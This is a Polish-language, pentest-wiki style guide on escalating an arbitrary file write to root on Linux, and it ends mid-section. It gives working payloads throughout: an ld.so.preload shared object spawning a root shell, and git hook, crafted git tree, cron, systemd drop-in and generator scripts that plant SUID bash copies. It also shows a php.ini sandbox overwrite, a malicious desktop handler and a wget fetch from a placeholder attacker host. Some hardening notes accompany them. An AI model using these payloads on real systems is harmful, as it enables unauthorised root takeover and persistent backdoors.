# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Dowolny zapis pliku jako root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` to systemowa lista obiektów współdzielonych, które konsolidator dynamiczny ładuje przed innymi obiektami współdzielonymi. Tryb bezpiecznego wykonywania wprowadza dodatkowe ograniczenia dotyczące wstępnego ładowania, dlatego ścieżka biblioteki, taka jak `/tmp/pe.so`, nie jest uniwersalną metodą dla plików binarnych SUID.\
Jeśli możesz utworzyć ten plik lub go zmodyfikować, proces, który go ładuje, załaduje wymienioną bibliotekę przed pozostałymi obiektami współdzielonymi, umożliwiając wykonanie kodu w kontekście tego procesu.<sup>[[12]](#references)</sup>

Na przykład: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Wynik OCR jako ograniczony zapis do pliku

Usługa OCR, która pozwala wywołującemu wybrać nazwę zapisywanego pliku, może zmienić rozpoznany tekst obrazu w mechanizm **ograniczonego zapisu do pliku** . Zapisane bajty to rozpoznany tekst, a nie bajty obrazu, więc sprawdź wynik OCR pod kątem błędów składniowych. Jeśli dozwolona lokalizacja docelowa umożliwia wykonywanie plików przez serwer WWW i dopuszcza nazwę pliku `.php`, ten tekst może zostać wykonany po wysłaniu żądania. W MakeSense lokalnie dostępna aplikacja OCR zapisywała tekst w `/saved/`; uruchomiony jako root serwer PHP wykonywał następnie zapisany plik jako root. Zapis był ograniczony do tego katalogu; nie wykazano traversalu ścieżki.<sup>[[37]](#references)</sup>

Uprawnienia uzyskane podczas wykonywania są uprawnieniami **procesu obsługującego PHP**, a nie automatycznie uprawnieniami procesu zapisującego tekst OCR. Sprawdź mapowanie wykonywania dla lokalizacji docelowej oraz tożsamość środowiska uruchomieniowego; zapisujący tekst OCR z uprawnieniami root nie spowoduje, że PHP będzie działać jako root, jeśli serwer WWW ma nieuprzywilejowane uprawnienia.<sup>[[37]](#references)</sup> Porównaj bezpośredni [schemat przesyłania plików do katalogu głównego serwera WWW](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Hooki Git

**Hooki Git** to wykonywalne skrypty uruchamiane w odpowiedzi na zdarzenia w repozytorium, w tym operacje zatwierdzania i scalania. Jeśli te działania wykonuje **uprzywilejowany skrypt lub użytkownik** , a osoba atakująca może **zapisywać w folderze `.git`**, hook może posłużyć do **eskalacji uprawnień**.<sup>[[13]](#references)</sup>

Można na przykład **wygenerować skrypt** w repozytorium Git, w **`.git/hooks`** , aby był uruchamiany za każdym razem, gdy tworzone jest nowe zatwierdzenie:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Traversal ścieżki podczas eksportowania drzewa Git z podwyższonymi uprawnieniami

Synchronizator z podwyższonymi uprawnieniami może pominąć checkout i zamiast tego wyliczyć elementy repozytorium kontrolowanego przez atakującego za pomocą `git ls-tree`, odczytać każdy obiekt blob poleceniem `git cat-file`, dołączyć zgłoszoną ścieżkę do katalogu przejściowego i samodzielnie zapisać plik. Staje się to **dowolnym zapisem pliku z uprawnieniami synchronizatora** , gdy synchronizator łączy `-c safe.directory=*` (wyłączenie zabezpieczenia Git dla repozytoriów należących do innego użytkownika) z brakiem sprawdzania, czy ścieżka docelowa pozostaje w obrębie katalogu. Bezwzględna nazwa wpisu drzewa sprawia, że `os.path.join(stage, name)` w Pythonie pomija `stage`; nazwa względna zawierająca `../` wydostaje się poza katalog, gdy system plików ją rozwiązuje. Ponieważ aplikacja materializuje surowe drzewo zamiast zlecać Gitowi jego checkout, odrzucanie ścieżek podczas checkoutu nie chroni miejsca zapisu.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Szukaj takiego wzorca kodu w usługach uruchamianych jako root, timerach, agentach wdrożeniowych, importerach szablonów oraz zadaniach tworzenia i przywracania kopii zapasowych:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Wpis drzewa jest zakodowany jako `<mode> SP <name> NUL <raw object ID>`. Opcja `git hash-object --literally` celowo dopuszcza dane obiektów, które mogą zostać odrzucone podczas zwykłego parsowania lub przez `git fsck`, dlatego w jednorazowym klonie można utworzyć drzewo, którego nazwa pliku jest bezwzględną ścieżką docelową. Ten przykład tworzy obiekt blob pliku cron, opakowuje spreparowane drzewo w commit i przesuwa na niego gałąź; wykorzystanie podatności nadal wymaga uprawnień do aktualizacji repozytorium używanego przez zadanie z podwyższonymi uprawnieniami oraz serwera Git, który akceptuje nieprawidłowy obiekt.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Utwardzanie zabezpieczeń musi obejmować zarówno przyjmowanie repozytoriów, jak i końcową operację na systemie plików:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Zastąp `safe.directory=*` listą dokładnie tych repozytoriów, którym usługa musi ufać, a przetwarzanie repozytoriów uruchamiaj — jeśli to możliwe — bez uprawnień roota.
- Przed utworzeniem plików odrzucaj nazwy bezwzględne oraz każdy składnik `.` lub `..`. Po połączeniu ścieżek sprowadź je do postaci kanonicznej i sprawdź, czy ścieżka docelowa nadal znajduje się w obrębie zamierzonego katalogu głównego.
- Unikaj wyścigów typu sprawdź, a potem otwórz, związanych z dowiązaniami symbolicznymi: otwieraj ścieżki względem zaufanego deskryptora katalogu, a w systemie Linux używaj `openat2()` z `RESOLVE_BENEATH` oraz `RESOLVE_NO_SYMLINKS` w przypadku ścieżek kontrolowanych przez atakującego.
- Zamiast odtwarzać mechanizm checkout na podstawie wyjścia poleceń niskiego poziomu, wykonuj zwykły checkout w odizolowanym katalogu. Jeśli wymagane jest przyjmowanie surowych obiektów, włącz walidację po stronie odbiorczej, na przykład `receive.fsckObjects=true`; nie obniżaj poziomu kontroli `receive.fsck.*` dotyczących ścieżek, potrzebnych do odrzucania spreparowanych drzew.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Wdrażanie konfiguracji z podwyższonymi uprawnieniami

Niektóre usługi zarządzające przechowują zamierzony stan systemu w pliku konfiguracyjnym, a następnie wdrażają go z podwyższonymi uprawnieniami. Na przykład [openmediavault przechowuje konfigurację w pliku `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), a jego [interfejs RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) może zastosować zmiany usług. Jeśli konto o niższych uprawnieniach może zapisywać ten plik lub go zastąpić, sprawdź, czy może również zażądać autoryzowanego wdrożenia oraz czy wybrany moduł odczytuje zmienione pole z uprawnieniami roota. Klucze kont SSH, zaplanowane polecenia i instalacja pakietów mają różne wymagania wstępne; sama obecność pliku ani możliwość zapisu do pliku XML nie dowodzą, że którekolwiek z tych działań jest możliwe. Sprawdź uprawnienia pliku i katalogu nadrzędnego, grupy użytkownika wywołującego i jego uprawnienia RPC, zainstalowaną wersję oraz faktyczny proces odczytujący konfigurację — nie edytuj jej ani nie wywołuj operacji zastosowania zmian podczas inwentaryzacji.

Definicje akcji Fail2Ban w katalogu `/etc/fail2ban/action.d/` stanowią kolejną granicę konfiguracji z podwyższonymi uprawnieniami. Użytkownik, który może zapisywać w tym katalogu i przeszukiwać go, może być w stanie zastąpić definicję akcji lub dodać jej nadpisanie, ale same uprawnienia katalogu nie dowodzą możliwości wykonania kodu. Potwierdź, że aktywna więzienie rzeczywiście wybiera podatną akcję, że usługa Fail2Ban wykonuje ją z wyższymi uprawnieniami oraz że nastąpi autoryzowane przeładowanie lub ponowne uruchomienie, a następnie pasujące zdarzenie blokady. Niepowiązane uprawnienie sudo do ponownego uruchomienia Fail2Ban ma znaczenie tylko wtedy, gdy dotyczy dokładnego wywołania usługi, a zmieniona definicja zostaje wczytana. [Dokumentacja konfiguracji akcji Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) opisuje zależność między katalogiem akcji a więzieniem; jej [przykładowa akcja](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) pokazuje, że `actionban` jest wykonywana po zablokowaniu adresu, z uprawnieniami użytkownika usługi. Podczas inwentaryzacji sprawdzaj uprawnienia i efektywną konfigurację, nie zmieniając akcji ani nie wywołując blokad.

Odrębna granica bezpieczeństwa występuje, gdy aktywne więzienie Fail2Ban używa akcji pocztowej wzbogaconej danymi WHOIS. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) dotyczyło niezaufanego tekstu WHOIS przekazywanego potokiem do programu `mail` z pakietu GNU mailutils, którego przetwarzanie znaków ucieczki mogło uruchomić polecenie. Użytkownik o niższych uprawnieniach, który może zapisywać pliki, może wpłynąć na odpowiedź, jeśli może zmienić konfigurację nadpisania serwera klienta WHOIS **wybranego w danej instalacji** ; W [dokumentacji Debiana `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) opisano jeden taki plik, ale jego ścieżka i zastosowanie zależą od instalacji. Sprawdź efektywne więzienie/działanie, tożsamość usługi, faktycznego klienta WHOIS i ścieżkę konfiguracji, implementację poczty, sposób sterowania odpowiedzią oraz zainstalowaną poprawkę dostawcy lub backport. Sam zapisywalny plik konfiguracji WHOIS, wersja Fail2Ban ani działanie pocztowe nie dowodzą istnienia tego łańcucha; podczas pasywnego rozpoznania unikaj odpytywania serwera zewnętrznego i wywoływania blokad.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Tworzenie plików przez TFTP i uprzywilejowane skrypty pakietów

Dostępna usługa TFTP może przekroczyć granicę kontenera lub użytkownika lokalnego, jeśli jej **efektywne** ustawienia tftpd-hpa powodują uruchomienie jako root, udostępniają katalog główny systemu plików jako katalog `--secure` i włączają opcję `--create`. [Podręcznik tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) opisuje opcje tworzenia plików i użytkownika. Może to umożliwić utworzenie nowego pliku w uprzywilejowanym katalogu konfiguracji, w tym `/etc/apt/apt.conf.d/`; zastąpienie istniejącego pliku może nadal być niemożliwe. [Podręcznik konfiguracji APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) opisuje polecenia `APT::Update::Pre-Invoke`. Uruchomione jako root polecenie `apt update` może stać się procesem działającym z wyższymi uprawnieniami **tylko wtedy** , gdy odczyta nowy plik konfiguracji. Potwierdź rzeczywiste argumenty i tożsamość działającego demona, osiągalność sieciową i filtrowanie, zasady tworzenia plików w docelowym katalogu, efektywny zakres konfiguracji APT oraz późniejsze wywołanie z uprzywilejowanymi uprawnieniami. Domyślny plik, zapisywalny katalog docelowy ani zaplanowane polecenie APT same w sobie nie dowodzą istnienia całej ścieżki. Pasywna analiza powinna ograniczać się do odczytu lokalnej konfiguracji i metadanych w określonym zakresie, bez wysyłania pliku ani uruchamiania APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron i pliki czasu

Jeśli możesz **zapisywać pliki związane z cronem, które są wykonywane przez roota**, zwykle możesz uzyskać wykonanie kodu przy następnym uruchomieniu zadania. Interesujące cele obejmują:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- Własny crontab roota w `/var/spool/cron/` lub `/var/spool/cron/crontabs/`
- Liczniki czasu `systemd` i uruchamiane przez nie usługi

Szybkie kontrole:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Typowe ścieżki nadużyć:

- **Dodaj zadanie crona uruchamiane przez roota** do `/etc/crontab` lub pliku w `/etc/cron.d/`
- **Zastąp skrypt** już wykonywany przez `run-parts`
- **Umieść backdoor w istniejącym celu licznika czasu** , modyfikując uruchamiany przez niego skrypt lub plik binarny

Minimalny przykład ładunku crona:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Jeśli możesz zapisywać pliki tylko w katalogu cron używanym przez `run-parts`, umieść tam plik wykonywalny:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` zazwyczaj ignoruje nazwy plików zawierające kropki, więc wybierz nazwę taką jak `backup`, a nie `backup.sh`.<sup>[[15]](#references)</sup>
- Niektóre systemy używają liczników czasu `systemd` zamiast klasycznego crona, ale zasada nadużycia jest taka sama: **zmodyfikuj to, co root wykona później**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Pliki usług i gniazd

Jeśli możesz zapisywać **pliki jednostek `systemd`** lub pliki, do których się odwołują, możesz uzyskać możliwość wykonywania kodu jako root, przeładowując i ponownie uruchamiając jednostkę albo czekając, aż zadziała ścieżka aktywacji usługi/gniazda.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Sprawdź też uprawnienia do zapisu i przeszukiwania samego katalogu jednostek systemowych, w tym listy ACL: użytkownik może utworzyć nową jednostkę w `/etc/systemd/system`, nawet gdy odczyt lub wyświetlanie zawartości katalogu jest zablokowane. Sama ta ścieżka niczego nie uruchamia. Potwierdź, że menedżer systemu załaduje nową jednostkę, że wywołujący ma efektywne uprawnienie `systemctl start` lub `restart` dla jej nazwy, umożliwiające uzyskanie uprawnień roota (albo inną uprzywilejowaną ścieżkę aktywacji), oraz że usługa działa z zamierzoną tożsamością. Zmiana na dysku istniejącej załadowanej jednostki może wymagać `daemon-reload`; jednostki o nowej nazwie są ładowane inaczej. Zanim uznasz regułę ponownego uruchamiania z symbolem wieloznacznym za wystarczającą, dokładnie sprawdź argumenty i wykluczenia sudo. Zobacz [ścieżkę wyszukiwania jednostek systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) i [zasady ładowania i przeładowywania systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Warto sprawdzić między innymi:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Nadpisania typu drop-in w `/etc/systemd/system/<unit>.d/*.conf`
- Skrypty/binaria usług wskazywane przez `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Zapisywalne ścieżki `EnvironmentFile=` wczytywane przez usługę działającą jako root

Szybkie sprawdzenia:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Typowe ścieżki nadużyć:

- **Zmień `ExecStart=`** w jednostce usługi należącej do roota, którą możesz modyfikować
- **Dodaj nadpisanie typu drop-in** ze złośliwym `ExecStart=` i najpierw wyczyść starą wartość
- **Umieść backdoora w skrypcie/binarium** , do którego jednostka już się odwołuje
- **Przejmij usługę aktywowaną przez gniazdo** , modyfikując odpowiadający jej plik `.service`, uruchamiany po otrzymaniu połączenia przez gniazdo

Przykładowe złośliwe nadpisanie:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Typowy przebieg aktywacji:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Jeśli nie możesz samodzielnie ponownie uruchamiać usług, ale możesz edytować jednostkę aktywowaną przez gniazdo, wystarczy być może **poczekać na połączenie klienta** , aby uruchomić jako root usługę z backdoorem.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Katalogi generatorów systemd

**Generatory systemowe** to pliki wykonywalne uruchamiane przez menedżera systemu przed wczytaniem plików jednostek — zarówno podczas rozruchu, jak i przeładowywania konfiguracji. Dlatego dostęp do zapisu w katalogu generatorów systemowych (lub do istniejącego pliku wykonywalnego generatora) umożliwia bezpośrednie wykonanie kodu jako root. Łatwo to przeoczyć podczas audytu, który sprawdza tylko pliki `*.service` i `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

Zwykła kolejność wyszukiwania to `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` i `/usr/lib/systemd/system-generators/` (niektóre dystrybucje udostępniają `/lib/systemd/system-generators/` za pośrednictwem scalonego `/usr`). Plik wykonywalny o tej samej nazwie w katalogu występującym wcześniej przesłania plik z późniejszego katalogu. Nie należy mylić tych **katalogów wejściowych zawierających pliki wykonywalne** z `/run/systemd/generator`, `/run/systemd/generator.early` i `/run/systemd/generator.late`, które zawierają tymczasowe jednostki wygenerowane przez generatory.<sup>[[35]](#references)</sup>

Szybkie sprawdzenia:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Nowo utworzony generator musi mieć ustawiony bit wykonywania. Jeśli mechanizm zapisu pozwala kontrolować bajty, ale nie uprawnienia, należy nadpisać istniejący, już wykonywalny generator; obcięcie pliku w miejscu zwykle zachowuje jego metadane. Jeśli katalog jest zapisywalny, utwórz nowy wpis i oznacz go jako wykonywalny.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Wywołanie `systemctl daemon-reload` dla menedżera **systemowego** wymaga odpowiednich uprawnień, ale ponownie uruchamia wszystkie generatory systemowe; w przeciwnym razie należy poczekać na przeładowanie z uprawnieniami, operację pakietu lub ponowne uruchomienie systemu. Katalogi generatorów użytkownika, takie jak `~/.config/systemd/user-generators/`, są uruchamiane przez menedżera użytkownika i same w sobie **nie** zapewniają uprawnień roota.<sup>[[35]](#references)</sup>

W ramach zabezpieczania systemu i poszukiwania zagrożeń sprawdzaj wszystkie składowe ścieżki i listy ACL, a nie tylko końcowe bity uprawnień; zapisuj bazowe sumy kontrolne i właścicieli pakietów generatorów oraz alertuj o utworzeniu, zmianie nazwy, zawartości lub uprawnień we wszystkich systemowych katalogach wejściowych generatorów. Monitorowanie zapisu jest ważne, ponieważ generator jednorazowy może usunąć się po wykonaniu, a drzewo wygenerowanych jednostek w `/run/systemd/generator*` jest odtwarzane przy następnym przeładowaniu.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Nadpisanie restrykcyjnego pliku `php.ini` używanego przez uprzywilejowaną piaskownicę PHP

Niektóre niestandardowe demony sprawdzają PHP dostarczone przez użytkownika, uruchamiając `php` z **restrykcyjnym plikiem `php.ini`** (na przykład `disable_functions=exec,system,...`). Jeśli kod uruchamiany w piaskownicy nadal ma **jakąkolwiek możliwość zapisu** (na przykład `file_put_contents`) i możesz uzyskać dostęp do **dokładnej ścieżki do pliku `php.ini`** używanego przez demona, możesz **nadpisać tę konfigurację** , aby znieść ograniczenia, a następnie przesłać drugi ładunek, który uruchomi się z podwyższonymi uprawnieniami.<sup>[[2]](#references)</sup>

Typowy przebieg:

1. Pierwszy ładunek nadpisuje konfigurację piaskownicy.
2. Drugi ładunek wykonuje kod po ponownym włączeniu niebezpiecznych funkcji.

Minimalny przykład (zastąp ścieżkę ścieżką używaną przez demona):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Jeśli demon działa jako root (lub sprawdza ścieżki należące do roota), drugie wykonanie zapewnia kontekst roota. Jest to w istocie **eskalacja uprawnień przez nadpisanie konfiguracji** , gdy środowisko uruchomieniowe piaskownicy nadal może zapisywać pliki.

### binfmt_misc

`binfmt_misc` udostępnia rejestracje w `/proc/sys/fs/binfmt_misc`; każda rejestracja wiąże wzorzec typu pliku z interpreterem. Wpływ na uprawnienia zależy od tego, kto może zmienić rejestrację i który proces później wykonuje pasujący plik, dlatego przed uznaniem tego za drogę eskalacji uprawnień należy zweryfikować te warunki.<sup>[[21]](#references)</sup>

Plik wykonywalny z `CAP_DAC_OVERRIDE` może stanowić odrębną drogę rejestracji, jeśli przyjmuje dane kontrolowane przez wywołującego i zapisuje je do `/proc/sys/fs/binfmt_misc/register`, nawet gdy wywołujący nie może bezpośrednio zapisywać w tym węźle. Podczas inwentaryzacji sprawdź dane wejściowe pomocnika i sposób zapisu, nie uruchamiając go. Jeśli zarejestrowana reguła używa flagi `C`, interpreter otrzymuje poświadczenia oparte na dopasowanym pliku binarnym; dopasowanie pliku SUID należącego do roota może więc spowodować uruchomienie interpretera kontrolowanego przez wywołującego z uprawnieniami roota. Potwierdź zamontowanie `binfmt_misc` i zasady rejestracji, efektywne możliwości pomocnika, dokładną regułę i ścieżkę interpretera, wykonywalny cel SUID oraz to, czy `no_new_privs` lub montowanie z opcją `nosuid` blokuje przejście na uprawnienia SUID. Sam bit możliwości lub ciąg ścieżki osadzonej w pliku to jedynie trop do dalszej analizy.<sup>[[21]](#references)</sup> Zobacz [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html), aby poznać warunki pomijania SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Nadpisywanie obsługi schematów (takich jak http: lub https:)

Środowiska graficzne używają skojarzeń MIME i wpisów pulpitu, aby wybrać aplikację obsługującą schematy URI; osoba atakująca, która może zapisywać odpowiednie katalogi konfiguracji użytkownika i wpisów pulpitu, może przekierować te schematy do kontrolowanego przez siebie programu uruchamiającego. Modyfikując plik `$HOME/.config/mimeapps.list`, aby przypisać obsługę adresów URL HTTP i HTTPS do złośliwego pliku (na przykład `x-scheme-handler/http=evil.desktop` i `x-scheme-handler/https=evil.desktop`), kliknięcie przez użytkownika może uruchomić ten wpis pulpitu.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Uruchamianie przez roota skryptów lub plików binarnych zapisywalnych przez użytkownika

Jeśli uprzywilejowany przepływ pracy uruchamia coś w rodzaju `/bin/sh /home/username/.../script` (lub dowolny plik binarny z katalogu należącego do nieuprzywilejowanego użytkownika), możesz przejąć nad nim kontrolę:<sup>[[1]](#references)</sup>

- **Wykryj uruchomienie:** monitoruj procesy za pomocą pspy, aby wychwycić uruchamianie przez roota ścieżek kontrolowanych przez użytkownika.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Potwierdź możliwość zapisu:** upewnij się, że zarówno plik docelowy, jak i jego katalog należą do Twojego użytkownika lub są przez niego zapisywalne.
- **Przejmij cel:** wykonaj kopię zapasową oryginalnego pliku binarnego lub skryptu i umieść ładunek tworzący powłokę SUID (lub wykonujący inną czynność z uprawnieniami roota), a następnie przywróć uprawnienia:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Wyzwól uprzywilejowaną czynność** (np. naciśnij przycisk interfejsu, który uruchamia program pomocniczy). Gdy root ponownie uruchomi przejętą ścieżkę, przejmij powłokę z podwyższonymi uprawnieniami za pomocą `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Modyfikacja plików binarnych z uprawnieniami roota wyłącznie w pamięci podręcznej stron

Niektóre błędy jądra nie modyfikują pliku **na dysku**. Zamiast tego pozwalają zmienić wyłącznie **kopię w pamięci podręcznej stron** czytelnego pliku. Jeśli możesz zaatakować plik binarny **setuid** lub inny **uruchamiany przez roota** , następne uruchomienie może wykonać bajty kontrolowane przez osobę atakującą z pamięci i podnieść jej uprawnienia, mimo że skrót pliku na dysku pozostaje niezmieniony.<sup>[[3]](#references)[[4]](#references)</sup>

Warto traktować to jako **prymityw umożliwiający zapis do pliku wyłącznie w czasie działania**:<sup>[[3]](#references)</sup>

- **Dysk pozostaje czysty**: i-węzeł i bajty zapisane na dysku nie ulegają zmianie
- **Pamięć jest zmodyfikowana**: procesy odczytujące lub wykonujące kod z buforowanej strony otrzymują treść zmienioną przez osobę atakującą
- **Efekt jest tymczasowy**: zmiana znika po ponownym uruchomieniu systemu lub usunięciu strony z pamięci podręcznej

Ten prymityw znajduje się pomiędzy klasycznym **dowolnym zapisem do pliku** a starszymi błędami **nadużywającymi pamięci podręcznej stron** , takimi jak Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW opierał się na wyścigu
- Dirty Pipe miał ograniczenia dotyczące pozycji zapisu
- Prymityw działający wyłącznie w pamięci podręcznej stron może być bardziej niezawodny, jeśli podatna ścieżka umożliwia bezpośredni zapis do buforowanych stron pliku

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Ogólny przebieg eskalacji uprawnień

1. Uzyskaj prymityw jądra umożliwiający zapis do **stron pamięci podręcznej opartych na pliku**
2. Użyj tego przeciwko **czytelnemu plikowi binarnemu z uprawnieniami uprzywilejowanymi** lub innemu plikowi uruchamianemu przez roota
3. Wywołaj wykonanie **zanim** strona zostanie usunięta z pamięci podręcznej
4. Uzyskaj możliwość wykonywania kodu jako root, gdy plik na dysku nadal wygląda na niezmodyfikowany

Typowe cele o dużej wartości:

- pliki binarne **setuid-root**
- Programy pomocnicze uruchamiane przez **usługi roota**
- Pliki binarne często uruchamiane z **kontenerów współdzielących jądro hosta i pamięć podręczną stron**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Przykładowa ścieżka AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) to dobry przykład tej klasy. Podatna ścieżka znajdowała się w linuksowym API kryptograficznym dla przestrzeni użytkownika (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` może przenosić odwołania do stron pamięci podręcznej stron z czytelnego pliku do listy rozproszonych buforów TX kryptografii
- Ścieżka deszyfrowania `algif_aead` w miejscu ponownie wykorzystywała bufory źródłowe i docelowe
- Następnie `authencesn` zapisywał do obszaru tagu docelowego
- gdy ten obszar nadal wskazywał strony pliku w pamięci podręcznej stron, zapis trafiał do **pamięci podręcznej stron pliku docelowego**

Interesująca jest więc nie sama podatność CVE, lecz pewien wzorzec:

- **przekaż strony pamięci podręcznej powiązane z plikiem do podsystemu jądra**
- spraw, by podsystem **potraktował je jako zapisywalne dane wyjściowe**
- wywołaj niewielkie, kontrolowane nadpisanie w pamięci

Publiczny PoC wykorzystywał powtarzane **zapisy 4-bajtowe** , aby zmodyfikować `/usr/bin/su` w pamięci, a następnie go uruchamiał.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Przykładowa ścieżka klonowania ESP / XFRM + netfilter TEE

DirtyClone (CVE-2026-43503) pokazuje inny wariant tego samego wzorca **zapisu do roota wyłącznie przez pamięć podręczną stron** , ale tym razem miejscem docelowym jest **deszyfrowanie IPsec ESP** , a nie `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Kluczową techniką jest **krok „prania” metadanych**:

- `splice()` umieszcza **stronę pamięci podręcznej stron powiązaną z plikiem i tylko do odczytu** w pakiecie ESP-in-UDP
- pierwotne zabezpieczenie przed DirtyFrag oznaczało ten skb flagą `SKBFL_SHARED_FRAG`, aby `esp_input()` wykonało **kopię przed deszyfrowaniem**
- netfilter `TEE` duplikuje pakiet za pośrednictwem `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
